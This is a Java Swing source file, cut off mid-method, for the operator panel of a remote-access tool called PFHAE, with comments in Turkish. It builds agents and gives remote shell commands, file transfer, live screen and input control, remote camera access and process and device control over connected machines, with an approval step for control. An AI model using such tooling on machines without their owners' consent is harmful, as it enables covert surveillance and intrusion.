package pfhae;

import javax.imageio.ImageIO;
import javax.swing.*;
import javax.swing.event.DocumentEvent;
import javax.swing.event.DocumentListener;
import javax.swing.table.DefaultTableModel;
import javax.swing.table.TableRowSorter;
import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.ByteArrayInputStream;
import java.io.File;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Date;
import java.util.List;
import java.util.Map;

/**
 * Arayüz (App 1) paneli — kontrol ekranı: token, WS adresi, hedef agent,
 * konsol, dosya, fare/klavye.
 */
public final class PanelUI {

    private final PanelMain app;
    private JFrame frame;
    private JTextArea log;
    private JLabel status;
    private JTextField tokenField;
    private JComboBox<String> wsCombo;
    private JComboBox<String> agentCombo;
    private JTextField cmdField;
    private JButton connectBtn;
    private JButton approvalBtn;
    private JButton buildBtn;
    private JButton cmdBtn;
    private JButton fileUpBtn;
    private JButton fileDownBtn;
    private SourceEditorPanel sourceEditor;
    /** Onay (control) gerektiren butonlar: onay yokken topluca devre dışı bırakılır. */
    private final List<JButton> controlButtons = new ArrayList<>();

// Faz 3 kontrol tab'ı
    private ScreenFrameView screenView;
    private JTextArea terminalArea;
    private LiveWindow liveWindow;
    private ServerWindow serverWindow;
    private JButton liveBtn;
    private JTabbedPane tabs;
    private JPanel taskPane, devicePane;
    private FsBrowserPanel fsBrowser;
    private DefaultTableModel procModel;
    private JTable procTable;
    private javax.swing.table.TableRowSorter<DefaultTableModel> taskSorter;
    private JTextField taskSearch;
    private JCheckBox taskAuto;
    private javax.swing.Timer taskTimer;
    private JLabel taskCount;
    private DefaultTableModel devModel;
    private JTable devTable;
    private javax.swing.table.TableRowSorter<DefaultTableModel> devSorter;
    private JTextField devSearch;
    private JCheckBox devAuto;
    private javax.swing.Timer devTimer;
    private JLabel devCount;
    private JButton devEnableBtn, devDisableBtn, devRestartBtn;
    private CameraWindow cameraWindow;
    private TerminalTab terminalTab;
    private boolean fsLoadedOnce, taskLoadedOnce, devLoadedOnce;

    // Faz 7: canlı ses çalar
    private final AudioPlayer audioPlayer = new AudioPlayer();

    // Faz 4: ana terminal (Genel) + makine listesi
    private JList<PanelMain.Machine> machineList;
    private DefaultListModel<PanelMain.Machine> machineModel;

    public PanelUI(PanelMain app) {
        this.app = app;
    }

    public void buildAndShow() {
        SwingUtilities.invokeLater(() -> {
            frame = new JFrame("PFHAE Arayüz (kontrol paneli)");
            frame.setDefaultCloseOperation(JFrame.DO_NOTHING_ON_CLOSE);
            frame.addWindowListener(new java.awt.event.WindowAdapter() {
                @Override
                public void windowClosing(java.awt.event.WindowEvent e) {
                    if (terminalTab != null) terminalTab.shutdown();
                    frame.dispose();
                    System.exit(0);
                }
            });
            frame.setLayout(new BorderLayout(8, 8));

            status = new JLabel("Bağlı değil.");
            status.setFont(status.getFont().deriveFont(Font.BOLD, 14f));

            JPanel top = new JPanel(new BorderLayout(4, 4));

            // ---- satır 1: bağlantı (Token / WS ayrı ve etiketli) ----
            JPanel row1 = new JPanel(new FlowLayout(FlowLayout.LEFT));
            row1.add(new JLabel("Token:"));
            tokenField = new JTextField(Token.raw(), 14);
            tokenField.setToolTipText("Gömülü doğru token önceden yazıldı; gerekirse değiştir.");
            row1.add(tokenField);

            row1.add(Box.createHorizontalStrut(18));
            row1.add(new JLabel("WS:"));
            wsCombo = new JComboBox<>(app.getWsHistory().toArray(new String[0]));
            wsCombo.setEditable(true);
            wsCombo.setPrototypeDisplayValue("ws://webwss.gelistiriyoruz.com/ws");
            wsCombo.setToolTipText("WebSocket adresi — yeni bir adres yazıp Bağlan'a basarsan geçmişe eklenir.");
            if (wsCombo.getItemCount() == 0) wsCombo.setSelectedItem(app.getWsUrl());
            row1.add(wsCombo);

            row1.add(Box.createHorizontalStrut(18));
            connectBtn = new JButton("Sunucuya Bağlan");
            buildBtn = new JButton("Agent Üret (build)");
            JButton panelBtn = new JButton("Panel Üret");
            panelBtn.setToolTipText("Paneli tek dosya EXE (veya JAR) olarak üretir (jlink + launcher).");
            approvalBtn = new JButton("Onay İste (Agent)");
            approvalBtn.setEnabled(false);

            connectBtn.addActionListener(e -> doConnect());
            buildBtn.addActionListener(e -> app.buildAgent());
            panelBtn.addActionListener(e -> app.buildPanel());
            approvalBtn.addActionListener(e -> app.requestApproval());

            row1.add(connectBtn);
            row1.add(buildBtn);
            row1.add(panelBtn);
            row1.add(approvalBtn);

            // ---- satır 2: hedef agent + konsol ----
            JPanel row2 = new JPanel(new FlowLayout(FlowLayout.LEFT));
            row2.add(new JLabel("Hedef:"));
            agentCombo = new JComboBox<>(new String[]{""});
            agentCombo.setToolTipText("Komut/dosya gönderilecek agent. 'agent' kalırsa varsayılan kullanılır.");
            agentCombo.addActionListener(e -> {
                app.setTargetAgent(agentCombo.getSelectedItem() == null ? "" : agentCombo.getSelectedItem().toString());
                updateButtons();
            });
            JButton refreshBtn = new JButton("Listeyi Yenile");
            refreshBtn.addActionListener(e -> app.refreshAgents());
            row2.add(agentCombo);
            row2.add(refreshBtn);
            JButton serverBtn = new JButton("Sunucu");
            serverBtn.setToolTipText("Faz 3 — WS sunucu yönetimi: istatistik, oturumlar, günlük, yeni sunucu");
            serverBtn.addActionListener(e -> openServerWindow());
            row2.add(serverBtn);
            JButton killAgentsBtn = new JButton("Agentları İmha Et");
            killAgentsBtn.setToolTipText("Karşı bilgisayardaki tüm PFHAE agent'larını tara ve seçtiklerini sonlandır");
            killAgentsBtn.addActionListener(e -> {
                app.requestAgentScan();
                append("Agent taranıyor...");
            });
            row2.add(killAgentsBtn);

            JPanel row3 = new JPanel(new FlowLayout(FlowLayout.LEFT));
            cmdField = new JTextField(28);
            cmdField.setToolTipText("agent üzerinde cmd /c ile çalıştırılacak komut");
            cmdBtn = new JButton("Komut Gönder");
            fileUpBtn = new JButton("Dosya Gönder");
            fileDownBtn = new JButton("Dosya Al");

            cmdBtn.addActionListener(e -> { app.sendCmd(cmdField.getText()); cmdField.setText(""); });
            fileUpBtn.addActionListener(e -> chooseAndSend());
            fileDownBtn.addActionListener(e -> promptAndGet());

            row3.add(cmdField);
            row3.add(cmdBtn);
            row3.add(fileUpBtn);
            row3.add(fileDownBtn);

            log = new JTextArea(18, 80);
            log.setEditable(false);
            log.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 11));

            JTabbedPane tabbed = new JTabbedPane();
            tabbed.addTab("Genel", buildGeneralPane());
            tabbed.addTab("Kontrol (F.3)", buildControlPane());
            fsBrowser = new FsBrowserPanel(app);
            tabbed.addTab("Dosya Tarayıcı", fsBrowser);
            sourceEditor = new SourceEditorPanel(app);
            tabbed.addTab("Editör (Kaynak)", sourceEditor);
            taskPane = buildTaskPane();
            tabbed.addTab("Görev Yöneticisi", taskPane);
            devicePane = buildDevicePane();
            tabbed.addTab("Aygıt Yöneticisi", devicePane);
            terminalTab = new TerminalTab(app);
            tabbed.addTab("Terminal", terminalTab);
            tabbed.setEnabledAt(1, true);
            tabbed.addChangeListener(e -> onTabChanged(tabbed.getSelectedComponent()));
            startAutoTimers();
            tabs = tabbed;

            top.add(status, BorderLayout.NORTH);
            JPanel rows = new JPanel(new GridLayout(3, 1));
            rows.add(row1);
            rows.add(row2);
            rows.add(row3);
            top.add(rows, BorderLayout.CENTER);

            frame.add(top, BorderLayout.NORTH);
            frame.add(tabbed, BorderLayout.CENTER);
            frame.setJMenuBar(buildMenu());

            frame.pack();
            frame.setSize(1440, 760);
            frame.setMinimumSize(new Dimension(1300, 640));
            frame.setLocationRelativeTo(null);
            frame.setVisible(true);
            updateButtons();
        });
    }

    private void doConnect() {
        app.setToken(tokenField.getText());
        Object sel = wsCombo.getSelectedItem();
        String url = sel == null ? "" : sel.toString().trim();
        if (!url.isEmpty()) {
            app.setWsUrl(url);
            refreshWsCombo();
        }
        connectBtn.setEnabled(false);
        status.setText("Bağlanıyor...");
        new Thread(() -> app.connect()).start();
    }

    /** Bağlantı durumuna göre bağlan butonunu ve durum etiketini günceller
     *  (kopunca buton yeniden etkinleşir — tek kullanımlık sorunu gider). */
    public void setConnectionState(boolean on) {
        SwingUtilities.invokeLater(() -> {
            connectBtn.setEnabled(!on);
            if (status != null) status.setText(on ? "Bağlı." : "Bağlı değil.");
            updateButtons();
        });
    }

    private void refreshWsCombo() {
        String keep = app.getWsUrl();
        wsCombo.setModel(new DefaultComboBoxModel<>(app.getWsHistory().toArray(new String[0])));
        wsCombo.setSelectedItem(keep);
    }

    /** "Genel" sekmeleri: sol = makine listesi, sağ = üst log, alt interaktif terminal. */
    private JPanel buildGeneralPane() {
        machineModel = new DefaultListModel<>();
        machineList = new JList<>(machineModel);
        machineList.setCellRenderer(new CellRenderer());
        machineList.setBorder(BorderFactory.createEmptyBorder(4, 4, 4, 4));
        JScrollPane listScroll = new JScrollPane(machineList);
        listScroll.setPreferredSize(new Dimension(300, 0));
        listScroll.setBorder(BorderFactory.createTitledBorder("Makineler"));

        // sol: makine listesi
        // sağ: yatay bölünmüş — üst: ana log, alt: interaktif terminal

        JScrollPane logScroll = new JScrollPane(log);
        logScroll.setBorder(BorderFactory.createTitledBorder("Günlük (Log)"));

        // interaktif terminal: çıktı alanı + giriş alanı
        terminalArea = new JTextArea(12, 80);
        terminalArea.setEditable(false);
        terminalArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 11));
        terminalArea.setBackground(new Color(24, 24, 24));
        terminalArea.setForeground(new Color(204, 204, 204));
        terminalArea.setCaretColor(Color.WHITE);
        JScrollPane termScroll = new JScrollPane(terminalArea);
        termScroll.setBorder(BorderFactory.createTitledBorder("Terminal"));

        JPanel termPanel = new JPanel(new BorderLayout(2, 2));
        termPanel.add(termScroll, BorderLayout.CENTER);

        JPanel termInput = new JPanel(new BorderLayout(4, 0));
        JTextField termField = new JTextField();
        termField.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 12));
        termField.setToolTipText("Uzak cmd komutu yazıp Enter'a basın");
        termField.addActionListener(e -> {
            String cmd = termField.getText();
            if (cmd == null || cmd.trim().isEmpty()) return;
            app.sendCmd(cmd.trim());
            termField.setText("");
        });
        JButton termSendBtn = new JButton("Çalıştır");
        termSendBtn.addActionListener(e -> termField.getActionListeners()[0].actionPerformed(null));
        termInput.add(termField, BorderLayout.CENTER);
        termInput.add(termSendBtn, BorderLayout.EAST);
        termPanel.add(termInput, BorderLayout.SOUTH);

        JSplitPane rightSplit = new JSplitPane(JSplitPane.VERTICAL_SPLIT, logScroll, termPanel);
        rightSplit.setDividerLocation(300);
        rightSplit.setResizeWeight(0.6);

        JSplitPane split = new JSplitPane(JSplitPane.HORIZONTAL_SPLIT, listScroll, rightSplit);
        split.setDividerLocation(310);
        split.setResizeWeight(0.22);
        JPanel p = new JPanel(new BorderLayout());
        p.add(split, BorderLayout.CENTER);
        return p;
    }

    /** Panel bağlanınca/agent_list gelince tabloyu yeniden çizer (EDT). */
    public void updateMachines(java.util.Collection<PanelMain.Machine> list) {
        SwingUtilities.invokeLater(() -> {
            if (machineModel == null) return;
            machineModel.clear();
            java.util.ArrayList<PanelMain.Machine> all = new java.util.ArrayList<>(list);
            all.sort((a, b) -> Boolean.compare(b.online, a.online));
            for (PanelMain.Machine m : all) machineModel.addElement(m);
        });
    }

    private static final class CellRenderer extends javax.swing.JPanel
            implements javax.swing.ListCellRenderer<PanelMain.Machine> {
        private final JLabel dot = new JLabel();
        private final JLabel text = new JLabel();
        CellRenderer() {
            setLayout(new BorderLayout(6, 0));
            add(dot, BorderLayout.WEST);
            add(text, BorderLayout.CENTER);
        }
        public java.awt.Component getListCellRendererComponent(
                javax.swing.JList<? extends PanelMain.Machine> list,
                PanelMain.Machine m, int index, boolean sel, boolean focus) {
            setBackground(sel ? list.getSelectionBackground() : list.getBackground());
            dot.setBackground(sel ? list.getSelectionBackground() : list.getBackground());
            dot.setText(m.online ? "●" : "○");
            dot.setForeground(m.online ? new java.awt.Color(0, 160, 60) : new java.awt.Color(150, 150, 150));
            String host = (m.host == null || m.host.isBlank() || "?".equals(m.host)) ? m.id : m.host;
            text.setText("<html><b>" + escape(host) + "</b> <span style='color:gray'>[" + escape(m.id)
                    + "]</span><br/><span style='color:#555'>" + ("—".equals(m.ip) ? "IP yok" : escape(m.ip))
                    + "</span></html>");
            text.setOpaque(false);
            return this;
        }
        private static String escape(String s) {
            return s == null ? "" : s.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;");
        }
    }

    /** Sunucu agent listesini güncellediğinde çağrılır (EDT üzerinde çalışır). */
    public void refreshAgents(List<String> ids) {
        SwingUtilities.invokeLater(() -> {
            String keep = agentCombo.getSelectedItem() == null ? "" : agentCombo.getSelectedItem().toString();
            agentCombo.removeAllItems();
            if (ids == null || ids.isEmpty()) {
                agentCombo.addItem("");
            } else {
                agentCombo.addItem("");
                for (String id : ids) agentCombo.addItem(id);
            }
            if (ids != null && ids.contains(keep)) {
                agentCombo.setSelectedItem(keep);
            } else if (agentCombo.getItemCount() > 0 && ids != null && !ids.isEmpty()) {
                agentCombo.setSelectedIndex(1);
            }
            app.setTargetAgent(agentCombo.getSelectedItem() == null ? "" : agentCombo.getSelectedItem().toString());
            updateButtons();
        });
    }

    private JPanel buildControlPane() {
        JPanel p = new JPanel(new BorderLayout(8, 8));

        JPanel topRow = new JPanel(new FlowLayout(FlowLayout.LEFT));
        JButton grab = new JButton("Ekranı Al");
        grab.addActionListener(e -> app.getScreen());
        topRow.add(grab);
        controlButtons.add(grab);

        liveBtn = new JButton("Canlı");
        liveBtn.setToolTipText("Ayrı pencerede canlı görüntü + fare/klavye senkron (max 30fps, 1080p)");
        liveBtn.addActionListener(e -> {
            if (liveBtn.getText().equals("Canlı")) {
                app.startLive();
                liveBtn.setText("Canlıyı Durdur");
            } else {
                app.stopLive();
                liveBtn.setText("Canlı");
            }
        });
        topRow.add(liveBtn);
        controlButtons.add(liveBtn);

        JButton pianoBtn = new JButton("Piyano");
        pianoBtn.setToolTipText("32 tuşlu piyano — karşı cihazda senkron ses");
        pianoBtn.addActionListener(e -> app.pianoWindow());
        topRow.add(pianoBtn);
        controlButtons.add(pianoBtn);

        JButton midiBtn = new JButton("MIDI Yükle");
        midiBtn.setToolTipText("Karşı cihazda çalınacak .mid dosyasını seç");
        midiBtn.addActionListener(e -> chooseAndPlayMidi());
        topRow.add(midiBtn);
        controlButtons.add(midiBtn);

        JPanel mouseBox = new JPanel(new FlowLayout(FlowLayout.LEFT));
        mouseBox.setBorder(BorderFactory.createTitledBorder("Fare"));
        mouseBox.add(new JLabel("Tıklama:"));
        mouseBox.add(btn("Sol", () -> app.mouseClick("left", false)));
        mouseBox.add(btn("Sağ", () -> app.mouseClick("right", false)));
        mouseBox.add(btn("Orta", () -> app.mouseClick("middle", false)));
        mouseBox.add(btn("Çift(Sol)", () -> app.mouseClick("left", true)));
        mouseBox.add(btn("▲", () -> app.mouseWheel(-3)));
        mouseBox.add(btn("▼", () -> app.mouseWheel(3)));

        JPanel keyBox = new JPanel(new FlowLayout(FlowLayout.LEFT));
        keyBox.setBorder(BorderFactory.createTitledBorder("Klavye"));
        JTextField typeField = new JTextField(16);
        keyBox.add(new JLabel("Yaz:"));
        keyBox.add(typeField);
        keyBox.add(btn("Yaz", () -> app.keyType(typeField.getText())));

        JTextField keyField = new JTextField(8);
        keyField.setToolTipText("Örn: ENTER, TAB, F5, CTRL, WIN");
        keyBox.add(new JLabel("Tuş:"));
        keyBox.add(keyField);
        keyBox.add(btn("Tuşa Bas", () -> app.keyPress(keyField.getText())));

        JPanel topArea = new JPanel(new BorderLayout());
        topArea.add(topRow, BorderLayout.NORTH);
        topArea.add(mouseBox, BorderLayout.CENTER);
        topArea.add(keyBox, BorderLayout.SOUTH);

        // Faz 7: statik ekran görüntüsü yerine canlı kare görünümü
        screenView = new ScreenFrameView();
        screenView.setFocusable(true);
        // Fare senkronu YALNIZCA canlı pencereda yapılır (screenView etkileşimsizdir):
        // ilk ekran görüntüsünün fareyi taşımaması için buraya dinleyici eklenmez.
        JScrollPane scroll = new JScrollPane(screenView);
        scroll.setPreferredSize(new Dimension(760, 460));
        scroll.setVerticalScrollBarPolicy(JScrollPane.VERTICAL_SCROLLBAR_AS_NEEDED);
        scroll.setHorizontalScrollBarPolicy(JScrollPane.HORIZONTAL_SCROLLBAR_AS_NEEDED);
        screenView.setPreferredSize(new Dimension(760, 460));

        terminalArea = new JTextArea(18, 80);
        terminalArea.setEditable(false);
        terminalArea.setFont(new Font(Font.MONOSPACED, Font.PLAIN, 11));
        JScrollPane termScroll = new JScrollPane(terminalArea);

        JTabbedPane area = new JTabbedPane();
        area.addTab("Ekran", scroll);
        area.addTab("Terminal", termScroll);

        p.add(topArea, BorderLayout.NORTH);
        p.add(area, BorderLayout.CENTER);
        return p;
    }

    private JButton btn(String name, Runnable r) {
        JButton b = new JButton(name);
        b.addActionListener(e -> {
            try {
                r.run();
            } catch (Exception ex) {
                append("Hata: " + ex.getMessage());
            }
        });
        controlButtons.add(b);
        return b;
    }

    /** Profesyonel menü çubuğu: araçlar ve sekmeler kısayolu. */
    private JMenuBar buildMenu() {
        JMenuBar bar = new JMenuBar();
        JMenu dosya = new JMenu("Dosya");
        JMenuItem mGet = new JMenuItem("Dosya Al (karaşı engezginden)");
        mGet.addActionListener(e -> promptAndGet());
        JMenuItem mUp = new JMenuItem("Dosya Gönder...");
        mUp.addActionListener(e -> chooseAndSend());
        JMenuItem cik = new JMenuItem("Çıkış");
        cik.addActionListener(e -> {
            if (frame != null) frame.dispose();
        });
        dosya.add(mGet);
        dosya.add(mUp);
        dosya.addSeparator();
        dosya.add(cik);

        JMenu araclar = new JMenu("Araçlar");
        JMenuItem agent = new JMenuItem("Agent Üret (build)...");
        agent.addActionListener(e -> app.buildAgent());
        JMenuItem panel = new JMenuItem("Panel Üret...");
        panel.addActionListener(e -> app.buildPanel());
        JMenuItem piyano = new JMenuItem("Piyano");
        piyano.addActionListener(e -> app.pianoWindow());
        JMenuItem kamera = new JMenuItem("Kamera");
        kamera.addActionListener(e -> app.cameraWindow());
        JMenuItem sunucu = new JMenuItem("Sunucu Yönetimi");
        sunucu.addActionListener(e -> openServerWindow());
        araclar.add(agent);
        araclar.add(panel);
        araclar.add(piyano);
        araclar.add(kamera);
        araclar.add(sunucu);

        JMenu sekmeler = new JMenu("Sekmeler");
        sekmeler.add(menuTab("Genel", 0));
        sekmeler.add(menuTab("Kontrol", 1));
        sekmeler.add(menuTab("Dosya Tarayıcı", 2));
        sekmeler.add(menuTab("Editör", 3));
        sekmeler.add(menuTab("Görev Yöneticisi", 4));
        sekmeler.add(menuTab("Aygıt Yöneticisi", 5));
        sekmeler.add(menuTab("Terminal", 6));

        bar.add(dosya);
        bar.add(araclar);
        bar.add(sekmeler);
        return bar;
    }

    private JMenuItem menuTab(String label, int index) {
        JMenuItem mi = new JMenuItem(label);
        mi.addActionListener(e -> {
            if (tabs != null) tabs.setSelectedIndex(index);
        });
        return mi;
    }

    /** Görev Yöneticisi sekmesi: süreç listesi + arama + otomatik yenile + sonlandır. */
    private JPanel buildTaskPane() {
        procModel = new DefaultTableModel(new String[]{"PID", "İşlem", "Bellek (MB)", "Pencere"}, 0);
        procTable = new JTable(procModel);
        procTable.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
        taskSorter = new TableRowSorter<>(procModel);
        procTable.setRowSorter(taskSorter);
        procTable.getTableHeader().setReorderingAllowed(false);

        JPanel p = new JPanel(new BorderLayout(6, 6));
        JToolBar tb = new JToolBar();
        tb.setFloatable(false);
        JButton refresh = new JButton("Yenile");
        refresh.setToolTipText("Süreç listesini yeniden al (Get-Process)");
        refresh.addActionListener(e -> app.requestProcs());
        tb.add(refresh);
        JButton kill = new JButton("Sonlandır");
        kill.setToolTipText("Seçili süreci force-kill (taskkill /F)");
        kill.addActionListener(e -> {
            int viewRow = procTable.getSelectedRow();
            if (viewRow < 0) { append("Önce bir süreç seçin."); return; }
            String pid = (String) procModel.getValueAt(procTable.convertRowIndexToModel(viewRow), 0);
            String name = String.valueOf(procModel.getValueAt(procTable.convertRowIndexToModel(viewRow), 1));
            if (JOptionPane.showConfirmDialog(frame, name + " (PID " + pid + ") sonlandırılsın mı?",
                    "Görev Yöneticisi", JOptionPane.YES_NO_OPTION, JOptionPane.WARNING_MESSAGE) == JOptionPane.YES_OPTION) {
                app.requestKill(pid);
            }
        });
        tb.add(kill);
        tb.addSeparator();
        taskAuto = new JCheckBox("Otomatik yenile");
        taskAuto.setToolTipText("Sekme görünürken süreç listesini ~3 sn'de bir tazele");
        tb.add(taskAuto);
        tb.addSeparator();
        tb.add(new JLabel("Ara:"));
        taskSearch = new JTextField(14);
        addFilterListener(taskSearch, () -> applyRowFilter(taskSorter, taskSearch));
        tb.add(taskSearch);
        p.add(tb, BorderLayout.NORTH);

        taskCount = new JLabel("  süreç listesi bekleniyor...");
        taskCount.setBorder(BorderFactory.createEmptyBorder(2, 6, 2, 6));
        p.add(taskCount, BorderLayout.SOUTH);
        p.add(new JScrollPane(procTable), BorderLayout.CENTER);
        return p;
    }

    /** Aygıt Yöneticisi sekmesi: aygıt listesi + arama + durum + aygıt eylemleri. */
    private JPanel buildDevicePane() {
        devModel = new DefaultTableModel(new String[]{"Cihaz", "Sınıf", "Durum", "InstanceId"}, 0);
        devTable = new JTable(devModel);
        devTable.setSelectionMode(ListSelectionModel.SINGLE_SELECTION);
        devSorter = new TableRowSorter<>(devModel);
        devTable.setRowSorter(devSorter);
        devTable.getTableHeader().setReorderingAllowed(false);
        devTable.setDefaultRenderer(Object.class, new javax.swing.table.DefaultTableCellRenderer() {
            @Override
            public Component getTableCellRendererComponent(JTable t, Object v, boolean sel, boolean focus,
                                                           int r, int c) {
                Component comp = super.getTableCellRendererComponent(t, v, sel, focus, r, c);
                if (!sel && c == 2) {
                    String st = String.valueOf(v);
                    if ("OK".equalsIgnoreCase(st)) setForeground(new Color(0, 130, 0));
                    else if ("Error".equalsIgnoreCase(st)) setForeground(new Color(200, 0, 0));
                    else setForeground(new Color(190, 130, 0));
                }
                return comp;
            }
        });

        JPanel p = new JPanel(new BorderLayout(6, 6));
        JToolBar tb = new JToolBar();
        tb.setFloatable(false);
        JButton refresh = new JButton("Yenile");
        refresh.addActionListener(e -> app.requestDevices());
        tb.add(refresh);
        tb.addSeparator();
        devEnableBtn = new JButton("Etkinleştir");
        devEnableBtn.setToolTipText("Aygıtı yeniden etkinleştir (yönetici gerekebilir)");
        devEnableBtn.setEnabled(false);
        devEnableBtn.addActionListener(e -> deviceAction("enable"));
        tb.add(devEnableBtn);
        devDisableBtn = new JButton("Devre Dışı");
        devDisableBtn.setToolTipText("Aygıtı devre dışı bırakır (yönetici gerekebilir)");
        devDisableBtn.setEnabled(false);
        devDisableBtn.addActionListener(e -> deviceAction("disable"));
        tb.add(devDisableBtn);
        devRestartBtn = new JButton("Yeniden Başlat");
        devRestartBtn.setToolTipText("Aygıtı devre dışı bırakıp yeniden etkinleştirir");
        devRestartBtn.setEnabled(false);
        devRestartBtn.addActionListener(e -> deviceAction("restart"));
        tb.add(devRestartBtn);
        JButton detail = new JButton("Ayrıntılar");
        detail.addActionListener(e -> showDeviceDetail());
        tb.add(detail);
        tb.addSeparator();
        devAuto = new JCheckBox("Otomatik yenile");
        tb.add(devAuto);
        tb.addSeparator();
        tb.add(new JLabel("Ara:"));
        devSearch = new JTextField(14);
        addFilterListener(devSearch, () -> applyRowFilter(devSorter, devSearch));
        tb.add(devSearch);
        p.add(tb, BorderLayout.NORTH);

        devCount = new JLabel(" ");
        devCount.setBorder(BorderFactory.createEmptyBorder(2, 6, 2, 6));
        p.add(devCount, BorderLayout.SOUTH);
        p.add(new JScrollPane(devTable), BorderLayout.CENTER);

        devTable.getSelectionModel().addListSelectionListener(e -> {
            boolean sel = devTable.getSelectedRow() >= 0;
            devEnableBtn.setEnabled(sel);
            devDisableBtn.setEnabled(sel);
            devRestartBtn.setEnabled(sel);
        });
        return p;
    }

    private void deviceAction(String action) {
        int viewRow = devTable.getSelectedRow();
        if (viewRow < 0) { append("Önce bir aygıt seçin."); return; }
        int modelRow = devTable.convertRowIndexToModel(viewRow);
        String inst = String.valueOf(devModel.getValueAt(modelRow, 3));
        String name = String.valueOf(devModel.getValueAt(modelRow, 0));
        String warn = "disable".equals(action) ? " aygıtı kullanılamaz hâle gelir." : "";
        int r = JOptionPane.showConfirmDialog(frame, name + " için '" + action + "' uygulansın mı?" + warn,
                "Aygıt Yöneticisi", JOptionPane.YES_NO_OPTION, JOptionPane.WARNING_MESSAGE);
        if (r == JOptionPane.YES_OPTION) app.deviceAction(inst, action);
    }

    private void showDeviceDetail() {
        int viewRow = devTable.getSelectedRow();
        if (viewRow < 0) return;
        int modelRow = devTable.convertRowIndexToModel(viewRow);
        JOptionPane.showMessageDialog(frame,
                "Cihaz:      " + devModel.getValueAt(modelRow, 0) + "\n"
                + "Sınıf:      " + devModel.getValueAt(modelRow, 1) + "\n"
                + "Durum:      " + devModel.getValueAt(modelRow, 2) + "\n"
                + "InstanceId: " + devModel.getValueAt(modelRow, 3),
                "Aygıt Ayrıntıları", JOptionPane.INFORMATION_MESSAGE);
    }

    /** Sekmeye girince hedef agent'ı yerel tazelenir (ilk açılışta ve otomatik yenile etkinken). */
    private void onTabChanged(Component comp) {
        if (comp == taskPane) {
            taskLoadedOnce = true;
            if (taskAuto != null && taskAuto.isSelected()) app.requestProcs();
        } else if (comp == devicePane) {
            devLoadedOnce = true;
            if (devAuto != null && devAuto.isSelected()) app.requestDevices();
        } else if (comp == fsBrowser) {
            if (!fsLoadedOnce) {
                fsLoadedOnce = true;
                app.requestFsPlaces();
                fsBrowser.refreshRoot();
            }
        }
    }

    private void startAutoTimers() {
        taskTimer = new javax.swing.Timer(3000, e -> {
            if (taskPane != null && taskPane.isShowing() && taskAuto != null && taskAuto.isSelected()) {
                app.requestProcs();
            }
        });
        taskTimer.start();
        devTimer = new javax.swing.Timer(4000, e -> {
            if (devicePane != null && devicePane.isShowing() && devAuto != null && devAuto.isSelected()) {
                app.requestDevices();
            }
        });
        devTimer.start();
    }

    private void addFilterListener(JTextField field, Runnable target) {
        field.getDocument().addDocumentListener(new DocumentListener() {
            public void insertUpdate(DocumentEvent e) { run(); }
            public void removeUpdate(DocumentEvent e) { run(); }
            public void changedUpdate(DocumentEvent e) { run(); }
            private void run() { SwingUtilities.invokeLater(target); }
        });
    }

    private static void applyRowFilter(TableRowSorter<DefaultTableModel> sorter, JTextField field) {
        if (sorter == null) return;
        String q = field.getText() == null ? "" : field.getText().trim().toLowerCase(java.util.Locale.ROOT);
        if (q.isEmpty()) {
            sorter.setRowFilter(null);
            return;
        }
        sorter.setRowFilter(new RowFilter<DefaultTableModel, Integer>() {
            @Override
            public boolean include(Entry<? extends DefaultTableModel, ? extends Integer> entry) {
                for (int i = entry.getModel().getColumnCount() - 1; i >= 0; i--) {
                    Object v = entry.getValue(i);
                    if (v != null && String.valueOf(v).toLowerCase(java.util.Locale.ROOT).contains(q)) return true;
                }
                return false;
            }
        });
    }

    /** Agent yanıtlarıyla sekmeleri dolduran entry'ler. */

    public void showFs(String path, String parent, String entries) {
        SwingUtilities.invokeLater(() -> {
            if (fsBrowser != null) fsBrowser.onEntries(path, parent, entries);
        });
    }

    public void showFsError(String message) {
        SwingUtilities.invokeLater(() -> {
            if (fsBrowser != null) fsBrowser.onError(message);
        });
    }

    public void showFsPlaces(String places) {
        SwingUtilities.invokeLater(() -> {
            if (fsBrowser != null) fsBrowser.setPlaces(places);
        });
    }

    public void refreshFsBrowser() {
        SwingUtilities.invokeLater(() -> {
            if (fsBrowser != null) fsBrowser.refreshCurrent();
        });
    }

    public void onTerminalOpened(String id, String shell, boolean admin) {
        SwingUtilities.invokeLater(() -> {
            if (terminalTab != null) terminalTab.onSessionOpened(id, shell, admin);
        });
    }

    public void onTerminalError(String id, String error) {
        SwingUtilities.invokeLater(() -> {
            if (terminalTab != null) terminalTab.onSessionOpenError(id, error);
        });
    }

    public void onTerminalOutput(String id, String stream, String data) {
        if (terminalTab != null) terminalTab.onOutput(id, stream, data);
    }

    public void showProcs(String lines) {
        SwingUtilities.invokeLater(() -> {
            procModel.setRowCount(0);
            int n = 0;
            if (lines != null) {
                for (String l : lines.split("\n")) {
                    if (l.isEmpty()) continue;
                    String[] c = l.split("\t", 4);
                    if (c.length >= 2) {
                        procModel.addRow(new Object[]{
                                c[0], c[1],
                                c.length >= 3 && !c[2].isEmpty() ? c[2] : "",
                                c.length >= 4 ? c[3] : ""
                        });
                        n++;
                    }
                }
            }
            if (taskCount != null) taskCount.setText(n + " süreç" + (n == 1 ? "" : ""));
        });
    }

    public void showDevices(String lines) {
        SwingUtilities.invokeLater(() -> {
            devModel.setRowCount(0);
            int n = 0;
            if (lines != null) {
                for (String l : lines.split("\n")) {
                    if (l.isEmpty()) continue;
                    String[] c = l.split("\t", 4);
                    if (c.length >= 1) {
                        devModel.addRow(new Object[]{
                                c[0], c.length > 1 ? c[1] : "", c.length > 2 ? c[2] : "",
                                c.length > 3 ? c[3] : ""
                        });
                        n++;
                    }
                }
            }
            if (devCount != null) devCount.setText(n + " aygıt");
        });
    }

    // ---------- uzak kamera ----------

    public void openCameraWindow() {
        SwingUtilities.invokeLater(() -> {
            if (cameraWindow != null && cameraWindow.isDisplayable()) {
                cameraWindow.toFront();
                return;
            }
            cameraWindow = new CameraWindow(app);
            cameraWindow.setVisible(true);
        });
    }

    public void setCameras(List<String> names) {
        SwingUtilities.invokeLater(() -> {
            if (cameraWindow != null && cameraWindow.isDisplayable()) {
                cameraWindow.setCameras(names);
            }
        });
    }

    public void showCameraFrame(String b64) {
        SwingUtilities.invokeLater(() -> {
